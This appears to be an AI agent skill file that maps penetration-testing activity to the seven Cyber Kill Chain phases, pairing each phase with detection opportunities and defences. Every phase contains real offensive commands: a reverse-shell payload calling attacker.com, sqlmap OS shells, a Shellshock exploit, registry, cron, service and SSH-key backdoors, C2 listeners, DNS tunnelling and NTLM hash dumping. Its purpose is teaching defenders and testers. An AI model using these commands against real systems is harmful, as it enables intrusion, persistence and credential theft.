---
name: cyber-kill-chain
description: >
  Lockheed Martin Cyber Kill Chain 7 phases: Reconnaissance, Weaponization,
  Delivery, Exploitation, Installation, Command & Control, Actions on
  Objectives. Mapping pentest activities to kill chain phases, detection
  opportunities per phase. Use when mapping attack activities to the Cyber
  Kill Chain framework.
---

# Cyber Kill Chain

## Purpose

Apply the Lockheed Martin Cyber Kill Chain model to penetration testing
engagements for structured attack planning, phase-by-phase documentation,
and identification of detection opportunities at each stage. This skill
maps common pentest tools and techniques to each of the seven kill chain
phases and identifies defensive measures that could break the chain.

## Prerequisites

- Understanding of the Cyber Kill Chain model (Hutchins, Cloppert, Amin 2011)
- Active penetration test engagement with defined scope
- Standard pentest toolset (Nmap, Metasploit, Cobalt Strike, Burp Suite)
- Knowledge of the target organization's defensive capabilities (if available)

## Core Workflow

### Phase 1 -- Reconnaissance

Gather information about the target to identify attack vectors.

**Attacker Goal:** Select and profile targets.

**Pentest Activities:**
```bash
# Passive reconnaissance
whois target.com
dig target.com ANY
amass enum -passive -d target.com
theHarvester -d target.com -b all

# Search for exposed credentials
# (use authorized breach databases only)

# Technology fingerprinting
whatweb target.com
shodan search hostname:target.com
censys search target.com

# Social media and OSINT
# LinkedIn employee enumeration
# GitHub code/secret scanning
trufflehog git https://github.com/target-org/repo
```

**Detection Opportunities:**
- Monitor for unusual DNS queries against organization domains
- Track web server access logs for reconnaissance patterns
- Alert on WHOIS lookups from unusual sources
- Monitor social media for targeted profiling

**Defensive Measures:** Limit public information exposure, monitor for recon

### Phase 2 -- Weaponization

Create a deliverable payload paired with an exploit.

**Attacker Goal:** Couple a remote access trojan with an exploit into a
deliverable payload.

**Pentest Activities:**
```bash
# Generate payloads
msfvenom -p windows/x64/meterpreter/reverse_https \
         LHOST=attacker.com LPORT=443 \
         -f exe -o payload.exe

# Create macro-enabled documents
# Use tools like macro_pack or custom VBA

# Prepare phishing templates
gophish  # Set up phishing campaign infrastructure

# Build custom exploits for identified vulnerabilities
# Obfuscate payloads to test detection
```

**Detection Opportunities:**
- This phase occurs on attacker infrastructure; limited direct detection
- Threat intelligence sharing may reveal known tooling signatures
- Monitor for newly registered lookalike domains

**Defensive Measures:** Threat intelligence, sandbox analysis capabilities

### Phase 3 -- Delivery

Transmit the weapon to the target environment.

**Attacker Goal:** Get the payload to the victim.

**Pentest Activities:**
```bash
# Email-based delivery (with authorization)
# Send phishing emails with payload via Gophish

# Web-based delivery
# Host payload on controlled infrastructure
python3 -m http.server 8080  # Simple delivery server

# Direct exploitation of public-facing services
sqlmap -u "https://target.com/page?id=1" --os-shell
nuclei -u https://target.com -t cves/ -severity critical

# USB drop (if physical testing is in scope)
# Prepare and deploy USB devices with payloads
```

**Detection Opportunities:**
- Email gateway filtering and sandboxing
- Web proxy content inspection
- IDS/IPS signature matching on network traffic
- USB device control policies

**Defensive Measures:** Email filtering, web proxies, endpoint protection

### Phase 4 -- Exploitation

Execute the payload on the target system.

**Attacker Goal:** Trigger the exploit to gain code execution.

**Pentest Activities:**
```bash
# Exploit public-facing application
msfconsole -q -x "use exploit/multi/http/apache_mod_cgi_bash_env_exec; \
  set RHOSTS target.com; set TARGETURI /cgi-bin/vuln.cgi; run"

# Client-side exploitation (from phishing)
# Victim opens malicious document -> macro executes payload

# Web application exploitation
# SQL injection -> command execution
# File upload -> web shell execution

# Browser exploitation
# Victim visits attacker-controlled page with browser exploit
```

**Detection Opportunities:**
- Endpoint Detection and Response (EDR) behavioral analysis
- Application whitelisting violations
- Exploit guard / EMET protections triggering
- Web Application Firewall (WAF) blocking exploit attempts

**Defensive Measures:** Patching, EDR, application whitelisting, WAF

### Phase 5 -- Installation

Establish persistence on the compromised system.

**Attacker Goal:** Install a backdoor or persistent access mechanism.

**Pentest Activities:**
```bash
# Windows persistence
reg add "HKCU\Software\Microsoft\Windows\CurrentVersion\Run" \
    /v Updater /t REG_SZ /d "C:\Users\user\payload.exe"
schtasks /create /tn "SystemUpdate" /tr "C:\payload.exe" \
    /sc onlogon /ru SYSTEM

# Linux persistence
echo "* * * * * /tmp/.backdoor" | crontab -
# SSH authorized_keys addition
echo "ssh-rsa AAAA... attacker@host" >> ~/.ssh/authorized_keys

# Web shell deployment
# Upload web shell to accessible web directory

# Service creation
sc create backdoor binPath= "C:\payload.exe" start= auto
```

**Detection Opportunities:**
- File integrity monitoring (new/modified files in system directories)
- Registry change monitoring on Windows
- Cron job auditing on Linux
- Service creation event logging (Event ID 7045)
- Autorun analysis

**Defensive Measures:** FIM, endpoint monitoring, application whitelisting

### Phase 6 -- Command and Control (C2)

Establish a communication channel for remote control.

**Attacker Goal:** Maintain reliable communication with compromised system.

**Pentest Activities:**
```bash
# HTTP/HTTPS C2
# Cobalt Strike, Sliver, or Metasploit listener
msfconsole -q -x "use exploit/multi/handler; \
  set PAYLOAD windows/x64/meterpreter/reverse_https; \
  set LHOST 0.0.0.0; set LPORT 443; run"

# DNS-based C2
# dnscat2 for DNS tunneling
dnscat2-server tunnel.attacker.com

# Domain fronting (test if org can detect)
# Use CDN-based domain fronting for C2 traffic

# Common C2 frameworks
# Cobalt Strike, Sliver, Mythic, Havoc
```

**Detection Opportunities:**
- Network traffic analysis for beaconing patterns
- DNS query analysis for tunneling indicators
- TLS certificate inspection
- JA3/JA3S fingerprinting of C2 traffic
- Proxy log analysis for unusual user agents or destinations

**Defensive Measures:** Network monitoring, DNS filtering, TLS inspection

### Phase 7 -- Actions on Objectives

Achieve the ultimate goal of the intrusion.

**Attacker Goal:** Accomplish mission objectives (data theft, destruction, etc.).

**Pentest Activities:**
```bash
# Data discovery and collection
find / -name "*.conf" -o -name "*.sql" -o -name "*.bak" 2>/dev/null
# Search for sensitive files, databases, credentials

# Privilege escalation to access critical systems
# Move laterally to high-value targets

# Demonstrate data exfiltration (proof of concept only)
# Compress and stage data
tar czf /tmp/evidence.tar.gz /path/to/sensitive/data

# Domain dominance (AD environments)
secretsdump.py domain/admin@dc01 -just-dc-ntlm

# Document the impact achievable from compromised position
```

**Detection Opportunities:**
- Data Loss Prevention (DLP) alerts
- Unusual data access patterns
- Large file transfers or compression activities
- Privileged account usage anomalies
- Database query auditing

**Defensive Measures:** DLP, access monitoring, data classification

## Quick Reference

| Kill Chain Phase      | Pentest Tools                    | Detection Point            |
|-----------------------|----------------------------------|----------------------------|
| Reconnaissance        | Amass, theHarvester, Shodan      | DNS/web log monitoring     |
| Weaponization         | MSFVenom, macro_pack             | Threat intelligence        |
| Delivery              | Gophish, SQLMap, Nuclei          | Email/web gateway          |
| Exploitation          | Metasploit, Burp Suite           | EDR, WAF, exploit guard    |
| Installation          | Custom scripts, web shells       | FIM, registry monitoring   |
| Command & Control     | Cobalt Strike, Sliver, dnscat2   | Network traffic analysis   |
| Actions on Objectives | Impacket, custom tools           | DLP, access monitoring     |

| Defense Strategy      | Kill Chain Phases Disrupted    | Example Controls             |
|-----------------------|--------------------------------|------------------------------|
| Detect                | All phases                     | SIEM, IDS, EDR               |
| Deny                  | Delivery, Exploitation         | Firewalls, patching          |
| Disrupt               | C2, Actions on Objectives      | Network segmentation         |
| Degrade               | C2, Installation               | Traffic shaping, DNS sinkhole|
| Deceive               | Reconnaissance, Delivery       | Honeypots, deception tech    |
| Contain               | Lateral Movement               | Microsegmentation            |

## Constraints

- The kill chain is linear; real attacks may loop or skip phases
- Map pentest activities even when phases overlap
- Document which phase each finding relates to
- Use the kill chain to identify the earliest detection opportunity
- Breaking the chain at any point prevents subsequent phases
- Always correlate kill chain mapping with ATT&CK for granularity
- Do not use the kill chain as a standalone testing methodology
- Pair with PTES or OWASP WSTG for comprehensive testing coverage
